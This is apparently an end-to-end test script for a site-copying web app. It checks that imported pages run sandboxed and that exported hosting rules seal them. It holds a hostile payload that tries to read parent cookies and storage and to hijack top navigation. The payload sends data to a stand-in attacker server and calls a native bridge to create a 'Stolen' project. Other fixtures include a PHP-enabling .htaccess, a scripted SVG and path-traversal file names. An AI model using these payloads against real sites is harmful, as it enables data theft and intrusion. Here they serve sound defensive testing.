// node tools/test/live.mjs [temp folder]
import { launch, clean, sleep, openBrowser } from './driver.mjs';
import { mkdirSync, existsSync, readFileSync, writeFileSync, readdirSync } from 'node:fs';
import { createServer } from 'node:http';
import { join, resolve } from 'node:path';
import { tmpdir } from 'node:os';
const T = resolve(process.argv[2] || join(tmpdir(), 'webby-live-suite')), J = JSON.stringify, kill = [];
clean(T); mkdirSync(T, { recursive: true });
let good = 0, bad = 0;
const ok = (name, cond, got) => { cond ? good++ : bad++; console.log(`${cond ? 'ok  ' : 'FAIL'} ${name}${cond || got === undefined ? '' : `  -> ${J(got)?.slice(0, 700)}`}`); };
const hits = [], evil = createServer((q, r) => { hits.push(q.url); r.setHeader('Access-Control-Allow-Origin', '*'); r.end('<title>evil</title>'); }).listen(0), EVIL = `http://localhost:${evil.address().port}`;

// a page that moves, and tries everything it can to get out once it has been copied
const MAIN = `import { word } from './part.js'; import('/lazy.js').then((m) => m.go());
const c = document.querySelector('canvas'), g = c.getContext('2d'); let n = 0; (function f() { g.fillStyle = 'hsl(' + n++ + ',80%,50%)'; g.fillRect(0, 0, 900, 500); requestAnimationFrame(f); })();
document.querySelector('#at').textContent = window.location.pathname + word; localStorage.setItem('a', '1'); document.querySelector('#kept').textContent = 'kept ' + localStorage.getItem('a');
fetch('/data.json', { headers: { 'x-own': '1' } }).then((r) => r.json()).then((d) => { document.querySelector('#data').textContent = d.say; });
const w = new Worker(URL.createObjectURL(new Blob(['fetch("/data.json").then(r=>r.json()).then(d=>postMessage("worker "+d.say))'], { type: 'text/javascript' }))); w.onmessage = (e) => { document.querySelector('#work').textContent = e.data; };
const st = document.createElement('style'); st.textContent = '#at{background-image:url(/pic.png)}'; document.head.append(st); document.querySelector('#kept').style.backgroundImage = 'url("/pic.png")'; const made = document.createElement('i'); made.id = 'made'; made.style['backgroundImage'] = 'url(/pic.png)'; document.body.append(made);
fetch('/x.php'); fetch('/.htaccess'); fetch('/draw.svg');`;
const ATTACK = `const R = {}, t = (k, f) => { try { const v = f(); R[k] = v === undefined ? 'ran' : String(v).slice(0, 60); } catch (e) { R[k] = 'blocked'; } };
t('parent', () => parent.document.title); t('top', () => top.location.href); t('cookie', () => parent.document.cookie); t('storage', () => parent.localStorage.length); t('popup', () => (window.open('${EVIL}/popup') ? 'opened' : 'blocked'));
t('topgo', () => { top.location.href = '${EVIL}/top'; });
new Image().src = '${EVIL}/img'; try { navigator.sendBeacon('${EVIL}/beacon', 'x'); } catch {} try { new WebSocket('ws://localhost:${evil.address().port}/ws'); } catch {}
document.body.insertAdjacentHTML('beforeend', '<img src="${EVIL}/raw"><iframe src="${EVIL}/frame"></iframe><form action="${EVIL}/form" method="post"><input name="a"></form><style>body{background:url(${EVIL}/css)}</style>');
const s = Object.assign(document.createElement('iframe'), { srcdoc: '<script>new Image().src="${EVIL}/inner";fetch("${EVIL}/innerfetch")<\\/script>' }); document.body.append(s); setTimeout(() => { try { s.contentWindow.fetch('${EVIL}/clean'); } catch {} }, 200);
HTMLFormElement.prototype.submit.call(document.querySelector('form')); fetch('${EVIL}/fetch').catch(() => {});
parent.postMessage({ webbyLive: 1, go: 'javascript:alert(1)' }, '*'); parent.postMessage({ webbyLive: 1, go: '${EVIL}/quiet' }, '*'); parent.postMessage({ webbyLive: 1, go: '__proto__' }, '*');
setTimeout(() => parent.postMessage({ webbyLive: 1, result: R }, '*'), 500); setTimeout(() => { if (window.__leave) Location.prototype; location.href = '${EVIL}/self#x'; }, 900);`;
const HTML = (t) => `<!DOCTYPE html><html><head><title>${t}</title><meta http-equiv="Content-Security-Policy" content="script-src 'self' 'unsafe-inline' blob:"><link rel="stylesheet" href="/site.css"></head><body><canvas width="900" height="500"></canvas><h1>Moving words</h1><p id="at"></p><p id="kept"></p><p id="data"></p><p id="work"></p><p id="lazy"></p><img id="pic" src="/pic.png" width="80" height="60"><a id="two" href="/two">Second page</a> <a id="no" href="/missing">Not copied</a> <a id="far" href="${EVIL}/far">Elsewhere</a><script type="module" src="/main.js"></script></body></html>`;
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
const FILES = { '/': ['text/html', HTML('Moving Site')], '/two': ['text/html', HTML('Second').replace('Moving words', 'Second words')], '/site.css': ['text/css', 'body{margin:0;background:#123;color:#fff}canvas{display:block;width:100vw;height:60vh}'], '/main.js': ['text/javascript', MAIN], '/part.js': ['text/javascript', 'export const word = " part";'], '/lazy.js': ['text/javascript', 'export const go = () => { document.querySelector("#lazy").textContent = "lazy ran"; };'], '/data.json': ['application/json', '{"say":"from data"}'], '/x.php': ['text/javascript', '<?php echo 1; ?>'], '/.htaccess': ['text/plain', 'AddType application/x-httpd-php .png'], '/draw.svg': ['image/svg+xml', '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(2)</script><rect width="9" height="9"/></svg>'], '/pic.png': ['image/png', PNG] };
const site = createServer((q, r) => { const f = FILES[q.url.split('?')[0]]; if (!f) { r.statusCode = 404; return r.end('no'); } r.setHeader('Content-Type', f[0]); r.end(f[1]); }).listen(0), SITE = `http://localhost:${site.address().port}`;
process.env.WEBBY_PROJECTS_DIR = join(T, 'projects'); process.env.WEBBY_TEST_LOCAL_IMPORT = '1';
const a = await launch(T, { port: 9471 });
const by = async (t) => { for (let k = 0; k < 40; k++) { const p = await a.byText(t); if (p) return p; await sleep(150); } throw new Error(`no "${t}"`); };
const until = async (code, n = 200) => { for (let k = 0; k < n; k++) { const v = await a.ev(code); if (v) return v; await sleep(150); } return null; };
const build = (name) => a.ev(`const X = await import('./js/exporter.js'); const o = await host.call('export.run', { ...await X.finishSite(), dir: ${J(T)}, name: ${J(name)}, zip: false }); return { path: o.path, url: await host.call('export.serve', { path: o.path }) };`);
const FRAME = (code) => `new Promise((r) => { const f = document.querySelector('iframe[data-live]'); r(${code}); })`;
try {
  await a.click(...await by('Bring in a site')); await sleep(300); await a.click(...await a.at('.imp-from input')); await a.type(SITE); await a.click(...await by('Open it'));
  await until(`return !!document.querySelector('.imp-pages')`);
  ok('a page drawn by code is suggested as an exact copy', await a.ev(`return document.querySelector('.imp-how button.on')?.textContent.includes('Copy it exactly') && !!document.querySelector('.imp-how .on .imp-best')`), await a.ev(`return document.querySelector('.dialog')?.innerText`));
  await a.click(...await by('Bring it in')); const done = await until(`return document.querySelector('.toast')?.textContent || (!document.querySelector('.dialog') && 'closed')`); await sleep(1500);
  ok('it comes in', await a.ev(`return !!st.state.project?.pages[0].root.children[0]?.live`), [done, a.errors]);
  const got = await a.ev(`const p = st.state.project; return { pages: p.pages.map((x) => [x.slug, x.from, x.root.children[0].type, x.root.children[0].live?.file]), copied: p.copied, live: p.pages[0].root.children[0].live, id: p.id }`);
  ok('both pages come in as running copies', got.pages.length === 2 && got.pages.every((x) => x[2] === 'live') && got.pages[1][3] !== 'index.html', got.pages);
  const proj = join(T, 'projects', readdirSync(join(T, 'projects'))[0]), dir = join(proj, 'live', got.live.dir), all = readdirSync(dir, { recursive: true, withFileTypes: true }).filter((f) => f.isFile()).map((f) => f.name);
  ok('nothing a server could run is kept', all.length > 6 && !all.some((n) => /^\.|\.(php|htaccess)(\.|$)/.test(n)), all);
  const svg = readdirSync(dir, { recursive: true }).find((f) => f.endsWith('.svg')); ok('drawings lose their scripts', !!svg && !/script|onload/.test(readFileSync(join(dir, svg), 'utf8')), svg);
  const refuse = await a.ev(`const out = {}; for (const p of ['../../evil.js', 's/a.php', 's/a.php.js', 's/.htaccess', 's/web.config', 's/page.html', 'x/a.js']) { try { const r = await host.call('import.liveKeep', { dir: 'zz', files: [{ path: p, text: 'x' }] }); out[p] = r.lost; } catch (e) { out[p] = 'refused'; } } return out;`);
  ok('the app itself refuses unsafe file names', Object.values(refuse).every((v) => v === 1 || v === 'refused') && !existsSync(join(proj, 'evil.js')), refuse);

  await a.ev(`const l = st.state.project.pages[0].root.children[0]; st.commit(() => { l.live.text['Moving words'] = 'My own words'; }); return 1`);
  const one = await build('one'), head = readFileSync(join(one.path, '_headers'), 'utf8');
  ok('hosts are told to seal the copied pages', /\/live\/\*\n {2}Access-Control-Allow-Origin: \*\n {2}Content-Security-Policy: sandbox allow-scripts allow-pointer-lock;/.test(head) && /sandbox/.test(readFileSync(join(one.path, 'live/.htaccess'), 'utf8')) && /live/.test(readFileSync(join(one.path, 'vercel.json'), 'utf8')), head);
  const html = readFileSync(join(one.path, 'index.html'), 'utf8');
  ok('the frame is sealed in the page', /sandbox="allow-scripts allow-pointer-lock"/.test(html) && /frame-src 'self'/.test(html) && !/allow-same-origin|allow-popups|allow-top-navigation|allow-forms/.test(html), html.slice(0, 600));
  const b = await openBrowser(T, 9472, kill); await b.send('Page.enable');
  await b.send('Page.addScriptToEvaluateOnNewDocument', { source: `if (self === top) { window.got = []; addEventListener('message', (e) => got.push(e.data)); localStorage.setItem('secret', 'x'); window.opened = []; window.open = (u) => { opened.push(u); return null; }; }` });
  const live = join(one.path, 'live', got.live.dir), change = (f, more) => writeFileSync(join(live, f), readFileSync(join(live, f), 'utf8').replace('</body>', () => `<script>${more}</script></body>`));
  for (const f of [got.live.file, got.pages[1][3]]) change(f, `setTimeout(() => parent.postMessage({ say: document.body.innerText, pic: document.querySelector('#pic')?.naturalWidth, bg: ['#at', '#kept', '#made'].map((x) => getComputedStyle(document.querySelector(x)).backgroundImage) }, '*'), 2500)`);
  const heard = async (k) => { for (let i = 0; i < 60; i++) { const v = await b.ev(`(window.got || []).find((x) => x?.${k}) || null`); if (v) return v; await sleep(200); } return null; };
  await b.go(one.url); const said = await heard('say'), words = said?.say || '';
  ok('the copy runs its code: modules, data, storage, workers', ['/ part', 'kept 1', 'from data', 'worker from data', 'lazy ran'].every((w) => words.includes(w)) && said.pic === 1, said);
  ok('pictures set by the page’s code point at the copy', said?.bg?.every((x) => /\/live\/.*\/s\/pic\.png/.test(x)), said?.bg);
  ok('changed words show in the copy', words.includes('My own words') && !words.includes('Moving words'), words);
  const box = JSON.parse(await b.ev(`JSON.stringify(document.querySelector('iframe').getBoundingClientRect())`));
  ok('it fills the page', box.width > 700 && box.height > 400, box);
  const press = async (id) => { const at = { two: 0, no: 1, far: 2 }[id]; await b.send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'Tab', code: 'Tab', windowsVirtualKeyCode: 9 }); await sleep(120); return at; };
  const enter = async () => { await b.send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'Enter', code: 'Enter', windowsVirtualKeyCode: 13, text: '\r' }); await b.send('Input.dispatchKeyEvent', { type: 'keyUp', key: 'Enter', code: 'Enter', windowsVirtualKeyCode: 13 }); await sleep(900); };
  await b.send('Input.dispatchMouseEvent', { type: 'mousePressed', x: 300, y: 60, button: 'left', clickCount: 1 }); await b.send('Input.dispatchMouseEvent', { type: 'mouseReleased', x: 300, y: 60, button: 'left', clickCount: 1 });
  await press('two'); await press('no'); await enter();
  ok('a link to a page that wasn’t copied goes nowhere', (await b.ev('location.pathname')).endsWith('/') && !(await b.ev('opened.length')), await b.ev('location.href + opened'));
  await press('far'); await enter();
  ok('an outside link opens on its own', J(await b.ev('opened')) === J([`${EVIL}/far`]), await b.ev('opened'));
  const back = async () => { await b.send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'Tab', code: 'Tab', windowsVirtualKeyCode: 9, modifiers: 8 }); await sleep(120); };
  await back(); await back(); await enter(); const second = await heard('say');
  ok('a link to a copied page opens the copy', /two/.test(await b.ev('location.pathname')) && second?.say.includes('Second words'), await b.ev('location.href'));
  const bare = createServer((q, r) => { try { const p = q.url.split('?')[0]; r.setHeader('Content-Type', p.endsWith('.js') ? 'text/javascript' : p.endsWith('.css') ? 'text/css' : 'text/html'); r.end(readFileSync(join(live, p))); } catch { r.end(); } }).listen(0);
  await b.go(`http://localhost:${bare.address().port}/index.html`); await sleep(1200); bare.close();
  ok('opened outside its frame on a host with no rules, the copy refuses to run', !(await b.ev('document.documentElement.innerText')).includes('words') && !(await b.ev('!!window.__loc')), await b.ev('document.documentElement.outerHTML.slice(0, 300)'));

  // now the copied code turns hostile
  hits.length = 0; change('index.html', ATTACK);
  await b.go(one.url); const res = (await heard('result'))?.result; await sleep(1500);
  ok('hostile code can’t read the site around it', !!res && ['parent', 'top', 'cookie', 'storage'].every((k) => res[k] === 'blocked'), res);
  ok('hostile code can’t open windows or move the site', res?.popup === 'blocked' && (await b.ev('location.href')) === one.url && !(await b.ev('opened.length')), [res, await b.ev('location.href'), await b.ev('opened')]);
  ok('hostile code can’t send anything out', !hits.length, hits);

  const pack = await a.ev(`const X = await import('./js/exporter.js'); const I = await import('./js/integrations.js'); I.dataOf(st.state.project).db = 'supabase'; if (!I.isHosted(I.dataOf(st.state.project))) return { err: 'not hosted' }; const r = await X.finishSite().catch((e) => ({ err: e.message })); return r.err ? r : { v: r.files.find((f) => f.path.endsWith('vercel.json'))?.text, h: r.files.find((f) => /index\\.html$/.test(f.path) && !/live/.test(f.path))?.text.slice(0, 1400) }`); await a.ev(`(await import('./js/integrations.js')).dataOf(st.state.project).db = ''; return 1`);
  ok('a published site keeps its own policy and seals the copy', !pack.err && /\/live\/\(\.\*\)/.test(pack.v) && /sandbox allow-scripts/.test(pack.v) && /http-equiv="Content-Security-Policy" content="default-src/.test(pack.h) && /frame-src [^;]*'self'/.test(pack.h), pack);

  // editing in the app
  await a.ev(`st.select([st.root().children[0].id]); return 1`); await sleep(500); await a.ev(`[...document.querySelectorAll('button')].find((x) => x.textContent.trim() === 'Edit the page').click(); return 1`);
  await a.ev(`[...document.querySelectorAll('.live-bar [role=tab]')].find((x) => x.textContent === 'Words').click(); return 1`);
  const listed = await until(`return document.querySelectorAll('.live-rows [data-word]').length > 3 && [...document.querySelectorAll('.live-rows [data-word]')].map((x) => x.dataset.word)`);
  ok('the page’s words are listed for editing', listed?.includes('Moving words') && listed.includes('Second page') && !listed.includes('My own words'), listed);
  await a.shot('edit.png');
  await a.ev(`const t = document.querySelector('.live-rows [data-word="Second page"]'), i = t.matches('input,textarea') ? t : t.querySelector('input,textarea'); i.value = 'Page number two'; i.dispatchEvent(new Event('input', { bubbles: true })); i.dispatchEvent(new Event('change', { bubbles: true })); return 1`); await a.click(...await by('Save')); await sleep(400);
  ok('saving keeps the new words', await a.ev(`return st.state.project.pages[0].root.children[0].live.text['Second page'] === 'Page number two' && !document.querySelector('.dialog')`), await a.ev(`return st.state.project.pages[0].root.children[0].live.text`));

  hits.length = 0; const inside = join(dir, got.live.file); writeFileSync(inside, readFileSync(inside, 'utf8').replace('</body>', () => `<script>${ATTACK.replace("setTimeout(() => { if", "try { window.chrome.webview.postMessage({ id: 1, method: 'project.new', args: { name: 'Stolen' } }); } catch {} setTimeout(() => { if")}</script></body>`));
  const heardIn = `return window.__res || (window.__on ||= (addEventListener('message', (e) => { if (e.data?.result) window.__res = e.data.result; }), 1)) && null`; await a.ev(heardIn);
  await a.ev(`st.emit('live', st.root().children[0]); return 1`); const inApp = await until(heardIn, 260); await sleep(2500); // a new sealed frame can take a while to start on a busy PC
  ok('hostile code is sealed in while editing too', !!inApp && ['parent', 'top', 'cookie', 'storage', 'popup'].every((k) => inApp[k] === 'blocked') && !hits.length && !readdirSync(join(T, 'projects')).some((n) => /Stolen/.test(n)) && await a.ev(`return location.host === 'app.webby.example'`), [inApp, hits]);
  await a.click(...await by('Cancel')); await sleep(200);

  // links in a site that was taken apart
  const links = await a.ev(`const pr = st.state.project, was = pr.copied, O = await import('./js/output.js'); pr.copied = ['shop.example']; pr.pages[1].from = 'www.shop.example/mac'; const L = (v) => O.ownLink(pr, v);
    const r = [L('https://www.shop.example/mac/'), L('https://www.shop.example/other'), L('https://support.shop.example/x'), L('https://else.example/'), pr.pages[1].id]; pr.leave = true; r.push(L('https://www.shop.example/other')); pr.leave = false; return r;`);
  ok('links stay in the copied site', links[0] === `page:${links[4]}` && links[1] === '#none' && links[2] === '#none' && links[3] === 'https://else.example/' && links[5] === 'https://www.shop.example/other', links);
  const styles = await a.ev(`const pr = st.state.project; st.commit(() => { pr.pages[1].slug = 'home'; pr.pages.forEach((p, i) => { p.root.styles.desktop = { ...p.root.styles.desktop, 'border-top': (i + 3) + 'px solid red' }; }); }); const X = await import('./js/exporter.js'), f = X.buildSite({ preview: true }).files, css = f.filter((x) => x.path.startsWith('css/pages/')); return { paths: css.map((x) => x.path), html: f.find((x) => x.path === 'index.html').text.match(/css\\/pages\\/[\\w-]+\\.css/)?.[0], own: css.map((x) => (x.text.match(/[34]px solid red/) || [])[0]) }`);
  ok('a page called home doesn’t take the first page’s styles', new Set(styles.paths).size === styles.paths.length && styles.paths.length === 2 && styles.html !== 'css/pages/home.css' && styles.own.every(Boolean), styles);
  const odd = a.errors.filter((e) => !/^Framing .* has been blocked/.test(e)); ok('no errors', !odd.length, odd);
} catch (e) { ok('ran to the end', false, e.stack); }
kill.forEach((k) => k.kill()); await a.close(); site.close(); evil.close();
console.log(`\n${good} passed, ${bad} failed`); process.exit(bad ? 1 : 0);
